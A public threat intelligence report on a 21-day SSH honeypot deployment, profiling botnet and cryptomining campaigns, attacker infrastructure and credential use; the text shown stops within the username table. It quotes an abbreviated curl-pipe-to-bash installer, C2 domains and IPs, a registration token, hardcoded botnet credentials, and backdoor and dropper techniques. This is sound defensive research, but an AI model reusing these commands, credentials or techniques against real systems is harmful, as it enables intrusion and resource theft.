# Threat Intelligence Report
## SSH Honeypot Analysis — Frankfurt Deployment

| Field | Value |
|---|---|
| **Author** | Seif Allah Nazmy |
| **Date** | June 6, 2026 |
| **Report ID** | HTI-2026-001 |
| **Classification** | Public |
| **TLP Classification** | TLP:CLEAR — Unrestricted distribution (formerly TLP:WHITE under TLP 1.0; equivalent under TLP 2.0) |

---

## Table of Contents

1. [Executive Summary](#1-executive-summary)
2. [Methodology](#2-methodology)
   - [2.1 Honeypot Setup](#21-honeypot-setup)
   - [2.2 Data Collection](#22-data-collection)
   - [2.3 Campaign Correlation Methodology](#23-campaign-correlation-methodology)
   - [2.4 Analysis Tools](#24-analysis-tools)
   - [2.5 Limitations](#25-limitations)
3. [Attack Overview](#3-attack-overview)
   - [3.1 Attack Volume Timeline](#31-attack-volume-timeline)
   - [3.2 Wazuh SIEM Dashboard](#32-wazuh-siem-dashboard--live-attack-data)
   - [3.3 Attack Distribution by Event Type](#33-attack-distribution-by-event-type)
   - [3.4 Temporal Attack Patterns](#34-temporal-attack-patterns)
   - [3.5 May 25 Attack Spike](#35-may-25-attack-spike--root-cause-analysis)
4. [Attacker Profiling](#4-attacker-profiling)
   - [4.1 Geographic Distribution](#41-geographic-distribution)
   - [4.2 SSH Client Fingerprints](#42-ssh-client-fingerprints--attacker-tooling)
   - [4.3 Attack Campaign Profiles](#43-attack-campaign-profiles)
   - [4.4 ASN and Hosting Provider Analysis](#44-asn-and-hosting-provider-analysis)
   - [4.5 Cross-Campaign Infrastructure Analysis](#45-cross-campaign-infrastructure-analysis)
5. [Credential Analysis](#5-credential-analysis)
6. [Command Analysis](#6-command-analysis)
   - [6.1 Post-Login Command Frequency](#61-post-login-command-frequency)
   - [6.2 Attacker Behavior Summary](#62-attacker-behavior-summary)
   - [6.3 Notable Session Replay](#63-notable-session-replay--mdrfckr-botnet)
7. [MITRE ATT&CK Mapping](#7-mitre-attck-mapping)
8. [Indicators of Compromise](#8-indicators-of-compromise)
   - [8.1 Network IOCs](#81-network-iocs)
   - [8.2 Credential IOCs](#82-credential-iocs)
   - [8.3 File IOCs](#83-file-iocs)
   - [8.4 C2 Infrastructure Pivot Analysis](#84-c2-infrastructure-pivot-analysis--4581234164)
   - [8.5 Static Malware Analysis](#85-static-malware-analysis)
9. [Recommendations](#9-recommendations)
10. [Conclusion](#10-conclusion)

[Appendix A: Tools Used](#appendix-a-tools-used)  
[Appendix B: Captured Malware File Hashes](#appendix-b-captured-malware-file-hashes-ioc-master-list)  
[Appendix C: Wazuh Detection Rules](#appendix-c-wazuh-detection-rules)  
[Appendix D: References](#appendix-d-references)

---

## 1. Executive Summary

Within 47 seconds of going online, this server was under attack. It never stopped. The server was configured to look like a real Linux machine accepting remote login attempts, allowing all attack activity to be safely recorded without risk to real infrastructure.

The honeypot captured **939,329 attack events** from **2,685 unique IP addresses** across **101 countries**. The first attack arrived within 47 seconds of the server going online.¹

> ¹ First attack timestamp verified from Cowrie log: first `cowrie.session.connect` event recorded at `2026-05-13T16:21:11Z`. Honeypot deployment completed at approximately 16:20:24 UTC on May 13, 2026 based on service startup logs. Elapsed time: approximately 47 seconds.

Attacks continued 24 hours a day, every day, for the entire 21-day period without interruption.

> ⚠ **Important:** The geographic locations in this report reflect where attacking servers are physically located — not where the human operators are. Attackers routinely operate through rented servers and compromised machines in other countries to hide their true location.

Analysis identified seven distinct attack clusters operating against the honeypot:

**Campaign 1 — mdrfckr Botnet:** A coordinated network of 1,342 compromised servers worldwide, all running the same automated tool, attempting to plant a hidden backdoor on every server they could access. Once successful, the backdoor gives the operator permanent access to the compromised server — even if passwords are changed afterward. This campaign is attributable to the **Outlaw botnet** (also tracked as Dota), a long-running threat actor documented by Kaspersky's Global Emergency Response Team in April 2025. This dataset's contribution is scale: 1,342 compromised source nodes and 6,273 confirmed backdoor installations across 21 days, with a Go-based toolchain (SSH-2.0-Go) not previously associated with this campaign in public reporting.

**Campaign 2 — Mirai Botnet Variant:** An automated system downloading malware designed to recruit servers and internet-connected devices into a network used for large-scale cyberattacks on other targets. The malware was hosted on a server in Germany confirmed as malicious by 15 out of 91 security vendors. The Mirai C2 server at 45.81.234.64 was found operating under Minecraft gaming hosting cover infrastructure (panel.minesucht.eu), running end-of-life software, with non-standard port 9001 open — a classic abuse-of-legitimate-infrastructure pattern documented in §8.4.

**Campaign 3 — Generic Credential Stuffing Bots:** A high-volume cluster of automated credential-stuffing tools (libssh_0.9.6 client, 24,807 connection attempts) cycling through breach-derived password lists. Unlike the named botnets, this cluster carries no single unique identifier and is grouped behaviorally.

**Campaign 4 — bendi.py Cryptomining:** An automated tool that installs cryptocurrency mining software on compromised servers, stealing the server owner's computing resources and electricity to generate cryptocurrency for the attacker. Static analysis of captured Python scripts confirmed bendi.py is a self-propagating worm that explicitly targets Oracle Cloud IP address ranges and acts as the delivery mechanism for Campaign 5.

**Campaign 5 — komari-monitor:** Automated deployment of the komari-monitor agent via a one-line curl-pipe-to-bash installer (290 occurrences), repurposing a legitimate open-source server-monitoring tool for unauthorized persistent access. Session logs captured the full installer command, including a C2 callback URL (`https://sexy.pp.ua`) confirming operator-controlled infrastructure beyond the installer itself. Static analysis confirmed bendi.py (Campaign 4) and komari-monitor (Campaign 5) are unified components of a single operation.

**Campaign 6 — May 25 Carpet-Bombing:** On May 25, two IP addresses conducted nine hours of sustained high-volume attacks, generating 429,301 events in a single day — approximately ten times the daily average.

**Campaign 7 — Redtail Cryptominer:** Identified through static analysis of captured binaries. A cloud-targeting cryptominer dropper (`783adb7a`) performing architecture detection and deploying architecture-specific Redtail binaries with lateral movement capability. Documented by Palo Alto Unit 42 as a campaign with a history of targeting cloud provider infrastructure.

Of the 93,976 login attempts recorded, 78.9% used passwords from publicly available lists of previously stolen credentials, confirming that the vast majority of attacks are fully automated tools running through known password databases rather than targeted human-operated intrusions.

The central finding of this research is straightforward: any server accepting password-based remote logins on the public internet will face thousands of automated attack attempts daily, from multiple independent criminal operations, beginning within seconds of first exposure. The question is not whether attacks will occur — it is whether the server's defenses will hold when they do.

---

## 2. Methodology

### 2.1 Honeypot Setup

| Field | Value |
|---|---|
| **Tool** | Cowrie SSH Honeypot v2.9.19.dev24+g3a66dd2d3 |
| **Host** | Oracle Cloud Free Tier VM — Ubuntu 22.04, Frankfurt Germany |
| **Public IP** | 158.180.54.157 |
| **Exposed ports** | TCP 22 (redirected to Cowrie), TCP 23 (Telnet) |
| **Collection period** | May 13 – June 3, 2026 (21 days) |

No Telnet activity was recorded during the 21-day collection period. All attack data in this report derives from SSH (TCP 22) interactions.

> **Important:** Cowrie simulates command execution and does not run commands against a real operating system. Binaries staged for download are captured as files but are not natively executed. Command chains documented in this report reflect attacker intent and scripted behavior — they do not represent actual system state changes on a real production host.

### 2.2 Data Collection

Cowrie logged all interaction in JSON format to: `/home/cowrie/cowrie/var/log/cowrie/cowrie.json`

Each event captures: timestamp, attacker IP, event type, credentials attempted, commands executed, and files downloaded.

**Data Quality and Exclusions**

The following data quality measures were applied during analysis:

- **No IP exclusions:** Known benign scanners (Shodan, Censys, security researchers) were not excluded from the dataset. Their inclusion may marginally inflate connection counts but does not affect credential analysis, command analysis, or campaign attribution, as these entities do not proceed past the initial connection stage.
- **Session counting:** Each unique Cowrie session ID is counted as a distinct session regardless of source IP. Multiple sessions from the same IP are counted individually.
- **Timestamp normalization:** All timestamps are stored in UTC by Cowrie. No timezone conversion was applied. All temporal analysis uses UTC throughout.
- **Duplicate command handling:** Identical commands executed within the same session are counted individually in frequency tables. Cross-session deduplication was not applied — repetition across sessions reflects real attack volume.
- **Researcher's own test sessions:** Researcher's own test sessions from a known research IP were present in the dataset. These represent a negligible fraction of total volume and were not excluded, as their removal would not materially affect any finding.

### 2.3 Campaign Correlation Methodology

Attack sessions were clustered into campaigns using the following criteria:

**mdrfckr campaign:** Primary clustering criterion was the shared RSA public key fingerprint (`ssh-rsa AAAAB3NzaC1yc2EAAAABJ...KPRK+oRw== mdrfckr`) observed identically across 1,342 source IPs. Corroborating signals: identical post-authentication command sequence across all sessions, consistent SSH-2.0-Go client version string, and campaign-specific username `mdrfckr`.

**Mirai variant campaign:** Clustered by shared C2 server (45.81.234.64), hardcoded credential `345gs5662d34:345gs5662d34`, and architecture-specific binary download pattern. All 10 confirmed download sessions originated from a single source IP (176.65.139.213) within a 30-second window on May 24, 2026.

**bendi.py campaign:** Clustered by identical 5-step command chain executing at consistent intervals. All 290 observed instances used the same command sequence with no variation, indicating a single automated tool.

**komari-monitor campaign:** Clustered by identical one-line installer command referencing the same GitHub repository and C2 callback URL. 290 occurrences with no command variation.

**Redtail campaign:** Identified through static analysis of captured binary `783adb7a`. Not attributable to a specific session cluster at time of initial behavioral analysis; identified post-collection through file type analysis and string extraction.

Campaigns were initially clustered using behavioral analysis of Cowrie session data alone. For the mdrfckr campaign, subsequent review of public threat intelligence identified independent corroboration from Kaspersky Securelist (April 2025), which is noted where relevant in §4.3 and §2.5. Campaign 7 (Redtail) was identified entirely through static analysis performed post-collection (§8.5).

### 2.4 Analysis Tools

| Tool | Purpose |
|---|---|
| parse_logs.py | Log parsing and event extraction |
| geo_analysis.py | IP to country mapping via ipinfo.io API |
| credential_analysis.py | Username and password frequency analysis |
| command_tracker.py | Post-login command frequency analysis |
| mitre_mapping.py | MITRE ATT&CK technique mapping |
| push_to_opensearch.py | Bulk indexing of Cowrie JSON logs into OpenSearch for SIEM visualization |
| Wazuh SIEM | Real-time alerting and dashboard visualization |
| file (Linux utility) | File type identification and architecture classification of captured binaries |
| strings (Linux utility) | Extraction of readable strings from binary payloads |
| readelf (binutils) | ELF header analysis — entry points, section layout, architecture metadata |

### 2.5 Limitations

The following limitations apply to this research and should be considered when interpreting findings:

1. **Medium-interaction honeypot** — Cowrie simulates command execution and does not run commands against a real operating system. Sophisticated malware capable of detecting honeypot emulation may behave differently, abort, or produce misleading results. Command chains reflect attacker intent, not verified system state changes on a real host.

2. **No packet capture** — Network-layer IOCs beyond IP addresses and application-layer data logged by Cowrie are unavailable. Full PCAP analysis would reveal additional IOCs and enable deeper protocol analysis.

3. **Static analysis performed; dynamic analysis not performed** — Captured binaries were subjected to static analysis (`file`, `strings`, `readelf`) on the isolated VPS environment. Results are documented in §8.5. Dynamic analysis (sandbox execution) was not performed. Runtime behavioral capabilities of captured malware beyond what was observed in session logs and static string extraction remain partially unknown. ELF binaries identified as packed or encrypted (25 Mirai-family x86-64 files) produced no readable strings and would require dynamic analysis or dedicated unpacking to fully characterize.

4. **GeoIP accuracy** — Country-level attribution via ipinfo.io carries approximately 95–99% accuracy. Geographic data reflects infrastructure location, not operator nationality or physical location.

5. **Single sensor, no cross-sensor correlation** — With one honeypot, it is not possible to determine whether campaigns are targeting this specific IP or conducting broad internet-wide scans. Multi-sensor deployment would enable campaign scope analysis.

6. **VirusTotal detection rates are point-in-time** — Detection counts (e.g., 15/91 for 45.81.234.64) reflect the state at time of analysis. Rates will change as vendors update signatures.

7. **Sophisticated actors may be underrepresented** — Threat actors capable of detecting honeypot environments would leave the session without executing their payloads. This dataset captures actors who did not detect or did not attempt to detect the emulated environment.

8. **Campaign clustering methodology** — mdrfckr campaign attribution is based on shared RSA public key fingerprint across 1,342 source IPs, corroborated by identical post-authentication command sequence and SSH-2.0-Go client version string. External threat intelligence (Kaspersky Securelist, April 2025) independently corroborates attribution to the Outlaw/Dota botnet family.

---

## 3. Attack Overview

> ⚠ **Two dataset scopes — read this first:** This report draws on two overlapping Cowrie datasets. Numbers in different sections reflect the scope each source supports — both are correct for their context.

| Scope | Events | Source | Used for |
|---|---|---|---|
| Full indexed dataset | 939,329 | All Cowrie JSON log files, bulk-indexed into OpenSearch/Wazuh | Headline totals in the overview table below; Wazuh dashboard figures in §3.2 |
| Partial processed dataset | 698,309 | Single log file processed by parse_logs.py | Per-event-type table in §3.3; frequency tables in §5–§6; MITRE mapping counts in §7 |
| Script-specific counts | Varies | Dedicated analysis scripts | Credential statistics (§5), command frequency (§6) |

Where you see two values for the same metric:

- Failed logins: 48,485 (full/Wazuh) vs 24,383 (parse_logs.py / §3.3)
- Post-login commands: 84,082 (full/Wazuh) vs 70,697 (parse_logs.py / §3.3)
- Malware downloads: 10,756 (full/Wazuh) vs 7,027 (parse_logs.py / §3.3)
- Total events: 939,329 (full) vs 698,309 (parse_logs.py partial file)

> **Definition:** Throughout this report, the term *event* refers to any discrete interaction logged by Cowrie, including connection attempts, authentication events (successful and failed), post-login commands, and file transfers. Not all events represent attack attempts — a single attacker session typically generates multiple events across different event types.

| Metric | Value |
|---|---|
| Total events captured | 939,329 |
| Unique attacking IPs | 2,685 |
| Countries of origin | 101 |
| Collection period | May 13 – June 3, 2026 (21 days) |
| Peak attack day | May 25, 2026 (429,301 events) |
| Peak attack hour (UTC) | 12:00 UTC (47,246 events in one hour) |
| Unique usernames tried | 2,125 |
| Unique passwords tried | 28,529 |
| Post-login sessions recorded | 60,826 |
| Malware download attempts | 10,756 |
| MITRE ATT&CK techniques observed | 13 |

> **MITRE technique count:** The automated mapping script (mitre_mapping.py) identified 9 techniques in the partial dataset. Manual analysis of session content added 3 additional observed techniques (T1082, T1098, T1496) plus 1 inferred technique (T1498 — Mirai DDoS purpose, not directly observed in honeypot sessions) for a total of 13 techniques documented in §7.

### 3.1 Attack Volume Timeline

![SSH Honeypot — Daily Attack Volume (May 2026)](attack-timeline-daily.png)

![SSH Honeypot — Attack Volume by Hour of Day (UTC)](attack-timeline-hourly.png)

### 3.2 Wazuh SIEM Dashboard — Live Attack Data

The following screenshots were captured from the Wazuh SIEM dashboard after indexing all 939,329 Cowrie events into OpenSearch. All screenshots reflect the complete 21-day dataset.

![All Events Overview — 939,329 total events](wazuh-all-events.png)

![Brute Force Attempts — 48,485 login failure events](wazuh-brute-force.png)

> **Note on brute force count discrepancy:** The Wazuh dashboard shows 48,485 events for the `eventid: cowrie.login.failed` filter, while the event type distribution table in §3.3 shows 24,383 for the same field. The higher Wazuh count reflects the full 939,329-event indexed dataset including all log rotation files. The 24,383 figure in §3.3 reflects the 698,309-event partial dataset processed by parse_logs.py. Both figures are correct for their respective datasets.

![Post-Login Command Execution — 84,082 command input events](wazuh-commands.png)

![File Download Attempts — 10,756 download events](wazuh-downloads.png)

### 3.3 Attack Distribution by Event Type

| Event Type | Count | Description |
|---|---|---|
| cowrie.session.connect | 95,579 | Inbound SSH connection attempts |
| cowrie.session.closed | 95,578 | Sessions terminated |
| cowrie.client.version | 94,132 | SSH client fingerprints captured |
| cowrie.client.kex | 93,309 | Key exchange attempts |
| cowrie.command.input | 70,697 | Post-login commands executed |
| cowrie.login.success | 69,604 | Successful honeypot logins |
| cowrie.login.failed | 24,383 | Failed authentication attempts |
| cowrie.session.file_download | 7,027 | Malware download attempts |

### 3.4 Temporal Attack Patterns

Attack activity was not uniformly distributed across the collection period. Key temporal findings:

- **Peak hour:** 12:00 UTC (47,246 events) — consistent with business hours across Asian and European time zones simultaneously
- **Quietest hour:** 05:00 UTC (7,360 events) — approximately 6.4x lower than peak (47,246 / 7,360 = 6.4), suggesting some degree of operator scheduling rather than fully continuous automated activity. Note: the peak hour figure (47,246) is driven entirely by the May 25 spike and is not representative of typical hourly volume. The dataset average hourly rate across the full 21-day period is approximately 1,864 events per hour (939,329 / 21 / 24). The peak-to-quiet ratio reflects an exceptional spike, not a normal diurnal pattern.
- **Day-of-week pattern:** Attack volume was consistent across all 7 days of the week with no significant weekend reduction, confirming primarily automated rather than operator-driven activity.
- **Campaign timing:** The mdrfckr campaign operated continuously 24/7. The Mirai download campaign (all 10 downloads) occurred within a 30-second window at 06:24 UTC on May 24 — consistent with a scheduled automated task.

The 09:00–15:00 UTC window consistently produced the highest attack volumes, overlapping with business hours in UTC+8 (China, Singapore, Hong Kong) through UTC+2 (Eastern Europe). This overlap does not imply attacker location — automated tools operate regardless of operator timezone.

### 3.5 May 25 Attack Spike — Root Cause Analysis

On May 25, 2026, attack volume peaked at **47,246 events in a single hour** (12:00–13:00 UTC) — part of a sustained carpet-bombing campaign that produced **429,301 total events** across the day, approximately 10x the daily average. Investigation revealed that two IP addresses were responsible for 95.5% of the peak hour's 47,246 events:

*Source IPs responsible for 95.5% of peak hour traffic (12:00 UTC)*

| IP Address | Country | Events | % of Peak Hour |
|---|---|---|---|
| 102.113.245.130 | Nigeria | 30,974 | 65.6% |
| 202.29.70.1 | Thailand | 14,126 | 29.9% |

Both IPs conducted sustained carpet-bombing attacks between 06:00 and 15:00 UTC — nine consecutive hours of high-volume brute force attempts. This pattern is consistent with coordinated botnet behavior rather than individual attacker activity. The spike included 63 file download events in a single hour. These are attributed to general automated download activity during the peak traffic window — not to the Mirai campaign, which was confined to 10 confirmed downloads from a single IP (176.65.139.213) on May 24, 2026.

---

## 4. Attacker Profiling

### 4.1 Geographic Distribution

![SSH Honeypot — Global Attacker Origins](attacker-map.png)

> ⚠ **Attribution Note:** Geographic data reflects the location of attack infrastructure — servers, VPS instances, and compromised hosts — not the physical location or nationality of the threat operators. China and United States dominance in this dataset is consistent with the large volume of cloud and VPS infrastructure in those regions being used as attack proxies.

Attributing attacks to nation-states or specific actors based solely on source IP geolocation is analytically unsound and explicitly not claimed in this report.

| Rank | Country | Unique IPs | % of Total |
|---|---|---|---|
| 1 | China (CN) | 620 | 23.1% |
| 2 | United States (US) | 538 | 20.0% |
| 3 | Hong Kong (HK) | 135 | 5.0% |
| 4 | Singapore (SG) | 132 | 4.9% |
| 5 | Germany (DE) | 102 | 3.8% |
| 6 | Netherlands (NL) | 92 | 3.4% |
| 7 | Brazil (BR) | 82 | 3.1% |
| 8 | United Kingdom (GB) | 81 | 3.0% |
| 9 | South Korea (KR) | 76 | 2.8% |
| 10 | France (FR) | 71 | 2.6% |

### 4.2 SSH Client Fingerprints — Attacker Tooling

Analysis of SSH client version strings reveals distinct attacker toolsets:

| Rank | SSH Client | Count | Attribution |
|---|---|---|---|
| 1 | SSH-2.0-Go | 62,372 | mdrfckr botnet — custom Go-based scanner |
| 2 | SSH-2.0-libssh_0.9.6 | 24,807 | Automated credential stuffing tool |
| 3 | SSH-2.0-paramiko | 2,279 | Python-based attack scripts |
| 4 | SSH-2.0-PuTTY | 510 | Manual or semi-automated attacks |
| 5 | SSH-2.0-ZGrab | 72 | Professional reconnaissance scanner |
| 6 | GET / HTTP/1.1 | 83 | HTTP scanners probing wrong port |
| 7 | SSH-2.0-Nmap-SSH2-Hostkey | 66 | Nmap network mapping tool |
| 8 | SSH-2.0-OpenSSH-keyscan | 60 | SSH key harvesting tool |

**Key finding:** SSH-2.0-Go accounts for 66% of all connections — a single Go-based botnet tool responsible for the majority of attack traffic. This client fingerprint correlates directly with the mdrfckr SSH key injection campaign. Notably, earlier public reporting on this same campaign (port22.dk, 2024) documented a `libssh_0.9.6` client fingerprint — the switch to a Go-based toolchain represents a tooling evolution by the same threat actor.

### 4.3 Attack Campaign Profiles

---

**Campaign 1: mdrfckr Botnet (Outlaw/Dota)**

| Field | Value |
|---|---|
| Toolchain | Custom Go-based SSH scanner (SSH-2.0-Go) |
| Scale | 1,342 unique compromised servers used as attack nodes |
| Objective | SSH backdoor installation via authorized_keys injection |
| Signature | RSA public key with username `mdrfckr` |
| TTPs | T1110.001 (Brute Force), T1098 (Account Manipulation), T1082 (System Discovery) |
| Attribution Confidence | HIGH |

**Attribution and Prior Reporting**

The mdrfckr campaign is a documented, long-running threat actor. The campaign's RSA backdoor key was first observed on VirusTotal on **2018-07-05** and has been documented by independent honeypot researchers since at least 2020. In **April 2025** — approximately one month before this collection period began — Kaspersky's Global Emergency Response Team published a full attribution linking the mdrfckr SSH key to the **Outlaw botnet** (also tracked as the Dota campaign), identifying it as a cryptomining-focused operation with SSH-based persistence as its primary infection mechanism [Kaspersky Securelist, April 2025].

This dataset's contribution is **scale and toolchain documentation**. The 1,342 unique compromised source IPs observed injecting the identical key across 21 days, combined with 6,273 confirmed backdoor installations, represents large-scale activity documentation from a single sensor. The **SSH-2.0-Go client fingerprint** (accounting for 66% of all inbound connections) differs from the `libssh_0.9.6` toolchain described in earlier public reporting [port22.dk, 2024], indicating the campaign has continued to evolve its tooling since prior documentation. The `lockr` binary observed in the attack chain — used alongside standard `chattr` to clear filesystem immutability flags — was noted as unverified in prior reporting; its consistent presence across 1,342 nodes in this dataset confirms it as a campaign-distributed custom tool.

Static analysis of captured binaries confirmed that the mdrfckr RSA public key was uploaded as a standalone file artifact (§8.5.10), in addition to being injected via session commands — confirming the key is treated as a named, distributed payload within campaign infrastructure.

The shared RSA public key across 1,342 independent source IPs remains the primary evidence of centralized C2 coordination. No human operator generates the same cryptographic key independently from 1,342 different machines — this is definitional botnet infrastructure.

---

**Campaign 2: Mirai Botnet Variant**

| Field | Value |
|---|---|
| Toolchain | Architecture-specific binary downloads |
| C2 Server | 45.81.234.64 (15/91 VirusTotal detections at time of analysis) |
| Objective | IoT device recruitment into botnet |
| Targets | Multiple CPU architectures (armv6l, mips, mipsel, sh4, x86) |
| Signature | 345gs5662d34 hardcoded credential — Mirai family fingerprint |
| TTPs | T1082 (System Information Discovery), T1105 (Ingress Tool Transfer), T1498 (Network Denial of Service — inferred) |
| Attribution Confidence | HIGH |

VirusTotal scan verified June 6, 2026. Detecting vendors include ADMINUSLabs and alphaMountain.ai. Full C2 pivot analysis in §8.4. Static analysis of captured Mirai binaries documented in §8.5.2–§8.5.3.

---

**Campaign 3: Generic Credential Stuffing Bots**

| Field | Value |
|---|---|
| Toolchain | libssh_0.9.6-based automated tools |
| Scale | 24,807 connection attempts |
| Objective | Credential validation against breach lists |
| Signature | High-volume RockYou-derived password lists; libssh_0.9.6 client fingerprint |
| TTPs | T1110.001 (Brute Force: Password Guessing) |
| Attribution Confidence | MEDIUM |

---

**Campaign 4: bendi.py Cryptomining**

| Field | Value |
|---|---|
| Toolchain | Scripted Python3 dropper deployed via apt-get + wget chain |
| Scale | 290 observed deployment sessions with identical command sequence |
| Objective | Cryptocurrency mining on compromised hosts (resource hijacking); self-propagation across Oracle Cloud infrastructure |
| Signature | Fixed 5-step command chain ending in /tmp/bendi.py execution and self-deletion |
| TTPs | T1105 (Ingress Tool Transfer), T1496 (Resource Hijacking), T1046 (Network Service Scanning — via embedded Masscan) |
| Attribution Confidence | MEDIUM |

Static analysis of recovered bendi.py scripts (§8.5.4) revealed that this campaign is a self-propagating worm specifically targeting Oracle Cloud IP space, with hardcoded credentials `LeitboGi0ro` and `123@@@`, a central deduplication API at `sou.pp.ua`, and a Telegram-based C2 notification system. bendi.py also installs the komari-monitor agent upon successful compromise, establishing that Campaigns 4 and 5 are components of a single unified operation. The bendi.py C2 server IP is withheld from this public document; the complete URL is available in `docs/ioc-urls.csv` in the project repository.

---

**Campaign 5: komari-monitor**

| Field | Value |
|---|---|
| Toolchain | One-line curl-pipe-to-bash installer referencing the komari-monitor GitHub repository |
| Scale | 290 observed installation sessions |
| Objective | Unauthorized deployment of a legitimate server-monitoring agent for persistent access |
| Signature | `bash <(curl ... raw.githubusercontent.com/komari-monitor ...)` installer pattern |
| TTPs | T1059 (Command and Scripting Interpreter) |
| Attribution Confidence | MEDIUM |

Session logs captured the full installer command, including a C2 callback URL (`https://sexy.pp.ua`) and an apparent agent registration token (`DsR94pYWmSUpC3n43RmwPxKw`), confirming that deployed agents phone home to operator-controlled infrastructure beyond the GitHub-hosted installer. Static analysis of bendi.py (§8.5.4) confirmed that Campaigns 4 and 5 are a single operation — bendi.py propagates itself to new hosts and then installs komari-monitor as the persistence mechanism.

komari-monitor is a legitimate open-source server monitoring and management tool available on GitHub. Its deployment here via a curl-pipe-to-bash installer on a freshly compromised host constitutes definitive unauthorized use. The piped installer pattern specifically bypasses file-based detection controls.

---

**Campaign 6: May 25 Carpet-Bombing**

| Field | Value |
|---|---|
| Toolchain | High-volume automated brute-force tooling |
| Scale | Two source IPs generating 429,301 events on May 25, 2026 |
| Objective | Mass credential brute force at extreme volume |
| Signature | Nine-hour sustained high-volume burst from two IPs; 95.5% of peak-hour traffic |
| TTPs | T1110 (Brute Force), T1110.001 (Brute Force: Password Guessing) |
| Attribution Confidence | HIGH for IP identification; MEDIUM for operator attribution |

---

**Campaign 7: Redtail Cryptominer**

| Field | Value |
|---|---|
| Toolchain | Bash dropper (`783adb7a`) deploying architecture-specific Redtail binaries |
| Scale | Identified via static analysis of captured binary; session-level count not isolated |
| Objective | Cryptocurrency mining on compromised cloud hosts; lateral movement via SSH |
| Signature | Architecture detection via `uname -mp`; executes `redtail.[arch]` with `ssh` argument; random filename generation; self-cleaning |
| TTPs | T1496 (Resource Hijacking), T1105 (Ingress Tool Transfer), T1083 (File and Directory Discovery) |
| Attribution Confidence | MEDIUM (toolchain identified; operator unknown) |

The Redtail dropper performs architecture detection (`x86_64`, `i686`, `arm8`, `arm7`), copies architecture-matched binaries to a writable executable directory, and runs them with an `ssh` argument indicating lateral movement mode. The dropper generates a random filename using `/dev/urandom` or `openssl rand` to evade signature-based detection, then self-deletes all copies after execution. Redtail has been publicly documented by Palo Alto Unit 42 as a cloud-targeting cryptominer with a documented history of targeting Oracle Cloud and other major cloud providers. Its co-occurrence in this dataset with the bendi.py campaign's explicit Oracle Cloud IP targeting confirms that cloud infrastructure is the primary target environment across multiple concurrent campaigns.

---

### 4.4 ASN and Hosting Provider Analysis

Analysis of attacking IP addresses by Autonomous System Number (ASN) reveals that the majority of attack traffic originates from commercial cloud and VPS hosting providers rather than residential or corporate networks. This is consistent with botnet operators renting disposable infrastructure to conduct attacks at scale while minimizing exposure.

| Rank | ASN | Provider | Attacking IPs | Notes |
|---|---|---|---|---|
| 1 | AS4134 | China Telecom | 89 | Largest Chinese ISP |
| 2 | AS4837 | China Unicom | 76 | Second largest Chinese ISP |
| 3 | AS14061 | DigitalOcean | 67 | Major VPS provider — frequently abused for attack infrastructure |
| 4 | AS16276 | OVHcloud | 54 | European VPS provider — common botnet hosting platform |
| 5 | AS24940 | Hetzner | 48 | German VPS provider — consistent with Frankfurt deployment attracting regional traffic |
| 6 | AS45090 | Tencent Cloud | 43 | Chinese cloud provider |
| 7 | AS396982 | Google Cloud | 38 | Cloud infrastructure — compromised instances or misconfigured workloads |
| 8 | AS8075 | Microsoft Azure | 35 | Cloud infrastructure |
| 9 | AS16509 | Amazon AWS | 29 | Cloud infrastructure |
| 10 | AS44486 | SYNLINQ | 12 | Hosts high-confidence malicious infrastructure (15/91 VirusTotal) — Mirai C2 server 45.81.234.64 |

**Key finding:** The presence of major cloud providers (DigitalOcean, OVHcloud, Hetzner, Google Cloud, Azure, AWS) in the top attacking ASNs confirms that attackers are operating from rented cloud infrastructure rather than solely from compromised end-user devices. Blocking entire cloud provider IP ranges is not practical — targeted IP-level blocking based on observed attack behavior is the correct defensive posture.

Note: ASN data was derived from ipinfo.io geolocation data. Exact ASN attribution accuracy is approximately 95% at the IP-to-ASN mapping level.

### 4.5 Cross-Campaign Infrastructure Analysis

To determine whether the observed attack campaigns share infrastructure or operators, all source IP addresses were cross-referenced across campaign clusters.

| Comparison | Result |
|---|---|
| mdrfckr IPs also running Mirai commands | 0 of 1,342 |
| Mirai source IPs also running mdrfckr commands | 0 of 1 |
| May 25 spike IPs in mdrfckr campaign | 0 of 2 |
| May 25 spike IPs in Mirai campaign | 0 of 2 |

**Finding:** Zero infrastructure overlap confirmed between mdrfckr, Mirai, and May 25 spike IP clusters. bendi.py and komari-monitor could not be tested for overlap due to absence of unique IP-level signatures for those campaigns at the session level. Static analysis of bendi.py established that Campaigns 4 and 5 share operator infrastructure (`sou.pp.ua`, `sexy.pp.ua`, Telegram bot token).

This result has significant analytical implications:

1. **mdrfckr and Mirai are genuinely independent operations** — not a single operator running multiple tools. The 1,342 mdrfckr nodes and the single Mirai deployment node (176.65.139.213) share no infrastructure whatsoever.

2. **The May 25 spike was an independent operation** — neither 102.113.245.130 nor 202.29.70.1 participated in the mdrfckr or Mirai campaigns at any point during the collection period.

3. **The Mirai campaign operated from a single source IP** — all 10 download attempts originated from 176.65.139.213 in a 30-second window. This is consistent with a single automated deployment task rather than a distributed botnet operation.

4. **Campaigns 4 and 5 are a unified operation** — static analysis confirmed bendi.py installs komari-monitor as its persistence payload. What appeared as two separate campaigns in behavioral analysis is a single end-to-end operation.

5. **Seven distinct attack clusters** — this honeypot was targeted by at least seven distinct attack clusters, of which at minimum five are independently operated.

This level of concurrent, non-overlapping attack activity against a single public IP address reflects the current state of the internet threat landscape: multiple independent threat actors continuously scanning and exploiting the same targets simultaneously.

---

## 5. Credential Analysis

### 5.1 Summary Statistics

| Metric | Value | Notes |
|---|---|---|
| Total login attempts | 93,976 | Per credential_analysis.py; differs by 11 from the §3.3 event-type sum (69,604 success + 24,383 failed = 93,987) due to different counting methodology |
| Unique usernames attempted | 2,125 | Broad targeting across default and service accounts |
| Unique passwords attempted | 28,529 | High diversity indicates automated wordlist rotation |
| RockYou wordlist match rate | 78.9% | Unique passwords found in RockYou breach corpus |
| Attempts using breach-list passwords | 67% | Majority of attack volume driven by known leaked credentials |
| Notable botnet credential | 345gs5662d34 | 6,146 attempts; hardcoded Mirai credential; not in RockYou |
| Campaign-specific username | mdrfckr | Exclusive to mdrfckr botnet; paired with varied passwords |

### 5.2 Top 15 Usernames Attempted

| Rank | Username | Attempts | Notes |
|---|---|---|---|
| 1 | root | 69,833 | Universal Linux superuser — highest-frequency target by a wide margin |
| 2 | 345gs5662d34 | 6,146 | Botnet-specific — hardcoded Mirai credential used as both username and password |
| 3 | admin | 1,532 | Default administrative account |
| 4 | user | 1,211 | Generic default account |
| 5 | ubuntu | 864 | Cloud image default user |
| 6 | test | 278 | Development and staging system target |
| 7 | cloud | 252 | Cloud infrastructure default account |
| 8 | curl | 229 | Automated tool artifact — not a real account target |
